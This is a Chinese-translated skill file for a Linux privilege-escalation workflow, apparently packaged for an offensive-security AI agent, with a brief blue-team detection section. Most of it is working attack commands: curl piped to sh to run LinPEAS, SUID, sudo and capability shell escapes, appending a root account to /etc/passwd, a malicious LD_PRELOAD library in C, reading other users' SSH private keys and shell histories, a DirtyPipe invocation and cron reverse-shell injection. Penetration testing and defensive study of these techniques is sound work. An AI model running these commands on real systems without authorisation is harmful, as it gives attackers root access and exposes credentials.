---
name: linux-privilege-escalation
title: Linux 提权
description: 利用内核漏洞、SUID 二进制、capabilities、cron 任务、PATH 劫持与配置错误的服务，在 Linux 系统上从低权限 shell 提升到 root。在渗透测试中取得 Linux 主机初始访问后使用本技能。涵盖使用 LinPEAS 的自动化枚举、手工技术、Docker/容器逃逸与 sudo 滥用，实现完整的提权。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [privilege-escalation, linux-privesc, suid, kernel-exploit, sudo-abuse, linpeas, pentest, root]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/infrastructure/linux-privilege-escalation/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Linux 提权

## 使用场景
- 在渗透测试中取得 Linux 系统初始访问（低权限 shell）之后
- 当你需要从 `www-data`、`nobody` 或普通用户提升到 `root` 时
- 在开展需要高权限的后渗透活动时


## 前置条件
- 对目标系统具有 shell 访问权限（用户或受限权限）
- 适用于目标操作系统的枚举工具（LinPEAS、WinPEAS 等）
- 理解目标操作系统的权限模型与常见配置错误
- 能够在目标上传输文件或编译工具

## 工作流程

### 阶段 1：自动化枚举

```bash
# LinPEAS — 全面的自动化枚举
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# 或传输后运行：
wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh -a 2>&1 | tee linpeas_output.txt

# Linux Exploit Suggester
./linux-exploit-suggester.sh

# pspy — 无需 root 监控进程（发现 cron 任务）
./pspy64 -f 2>&1 | tee pspy_output.txt
```

### 阶段 2：快速突破口

```bash
# 检查 sudo 权限（首先要检查的事项）
sudo -l
# 查找：(ALL) NOPASSWD: /usr/bin/vim → GTFOBins
# 查找：env_keep+="LD_PRELOAD" → LD_PRELOAD 利用

# 检查 SUID 二进制
find / -perm -4000 -type f 2>/dev/null
# 与 GTFOBins 交叉比对：https://gtfobins.github.io/

# 检查 capabilities
getcap -r / 2>/dev/null
# 带 cap_setuid 的 python3 → python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# 检查 /etc/passwd 是否可写
ls -la /etc/passwd
# 若可写：echo 'hacker:$(openssl passwd -1 password):0:0::/root:/bin/bash' >> /etc/passwd

# 检查 /etc/shadow 是否可写
ls -la /etc/shadow

# 检查 SSH 密钥
find / -name "id_rsa" -o -name "id_ed25519" 2>/dev/null
cat /home/*/.ssh/id_rsa

# 检查历史文件
cat ~/.bash_history
cat /home/*/.bash_history
# 在命令历史中寻找密码
```

### 阶段 3：SUID/SGID 利用

```bash
# 查找 SUID 二进制
find / -perm -4000 -type f 2>/dev/null

# 常见 SUID 提权（通过 GTFOBins）：

# 带 SUID 的 find
find . -exec /bin/bash -p \;

# 带 SUID 的 vim/vi
vim -c ':!/bin/bash'

# 带 SUID 的 python
python3 -c 'import os; os.execl("/bin/bash", "bash", "-p")'

# nmap（旧版本）
nmap --interactive
!sh

# 带 SUID 的 cp — 覆盖 /etc/passwd
cp /etc/passwd /tmp/passwd.bak
echo 'hacker:$1$salt$hash:0:0::/root:/bin/bash' > /tmp/newpasswd
cp /tmp/newpasswd /etc/passwd

# pkexec（CVE-2021-4034 — PwnKit）
# 影响几乎所有安装了 polkit 的 Linux 发行版
```

### 阶段 4：Sudo 滥用

```bash
# 检查 sudo -l 输出并与 GTFOBins 匹配

# sudo vim
sudo vim -c '!bash'

# sudo find
sudo find / -exec /bin/bash \;

# sudo awk
sudo awk 'BEGIN {system("/bin/bash")}'

# sudo python
sudo python3 -c 'import os; os.system("/bin/bash")'

# sudo less/more
sudo less /etc/hosts
!/bin/bash

# sudo tar
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash

# LD_PRELOAD 利用（如果存在 env_keep+="LD_PRELOAD"）
# 创建恶意共享库：
cat > /tmp/shell.c << 'EOF'
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0,0,0);
    system("/bin/bash -p");
}
EOF
gcc -fPIC -shared -o /tmp/shell.so /tmp/shell.c -nostartfiles
sudo LD_PRELOAD=/tmp/shell.so /usr/bin/allowed_binary
```

### 阶段 5：Cron 任务利用

```bash
# 列出 cron 任务
cat /etc/crontab
ls -la /etc/cron.*
crontab -l
cat /var/spool/cron/crontabs/*

# 检查可写的 cron 脚本
ls -la /path/to/cron/script.sh
# 若可写：注入反向 shell

# Cron PATH 利用
# 如果 crontab 中包含：PATH=/home/user:/usr/local/bin:/usr/bin
# 并运行：script.sh（不带完整路径）
# 则创建带有反向 shell 的 /home/user/script.sh

# 使用 pspy 监控 cron
./pspy64
# 观察周期性的 root 进程
```

### 阶段 6：内核漏洞

```bash
# 获取内核版本
uname -a
cat /etc/os-release

# 检查已知内核漏洞
./linux-exploit-suggester.sh

# 主要内核漏洞：
# DirtyPipe (CVE-2022-0847) — Linux 5.8+
# DirtyCow (CVE-2016-5195) — Linux 2.x-4.x
# PwnKit (CVE-2021-4034) — polkit pkexec
# Baron Samedit (CVE-2021-3156) — sudo 堆溢出
# Looney Tunables (CVE-2023-4911) — glibc ld.so

# DirtyPipe 漏洞利用
gcc dirtypipe.c -o dirtypipe
./dirtypipe /etc/passwd 1 "${injected_line}"
```

## 🔵 蓝队检测
- **文件完整性监控**：对 SUID/SGID 二进制的变更告警
- **审计日志**：监控 sudo 使用、capabilities 变更与 cron 修改
- **补丁管理**：保持内核与系统软件包更新
- **最小权限原则**：最小化 sudo 权限与 SUID 二进制
- **SELinux/AppArmor**：强制执行强制访问控制

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| SUID | Set User ID — 二进制以文件所有者（通常是 root）身份运行 |
| Capabilities | 细粒度权限，替代完整的 root 权限 |
| GTFOBins | 可被利用的 Unix 二进制数据库 |
| PATH 劫持 | 滥用 PATH 变量执行恶意二进制 |
| LD_PRELOAD | 在合法共享库之前加载恶意共享库 |
| 内核漏洞 | 利用 Linux 内核漏洞获取 root |

## 输出格式
```
Linux 提权报告
==================================
初始访问：www-data（通过 Web Shell）
目标：Ubuntu 22.04 LTS（内核 5.15.0-88）
方法：SUID 二进制（带 cap_setuid 的 python3）

提权路径：
  www-data → python3 cap_setuid → root

证据：
  $ getcap -r / 2>/dev/null
  /usr/bin/python3 = cap_setuid+ep
  
  $ python3 -c 'import os; os.setuid(0); os.system("id")'
  uid=0(root) gid=33(www-data) groups=33(www-data)

修复建议：
1. 移除 python3 的 cap_setuid：setcap -r /usr/bin/python3
2. 审计所有 capabilities：getcap -r / 2>/dev/null
3. 以 enforcing 模式部署 SELinux
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- GTFOBins：[SUID/Sudo/Capabilities](https://gtfobins.github.io/)
- HackTricks：[Linux Privilege Escalation](https://book.hacktricks.xyz/linux-hardening/privilege-escalation)
- LinPEAS：[GitHub](https://github.com/carlospolop/PEASS-ng)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/infrastructure/linux-privilege-escalation/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
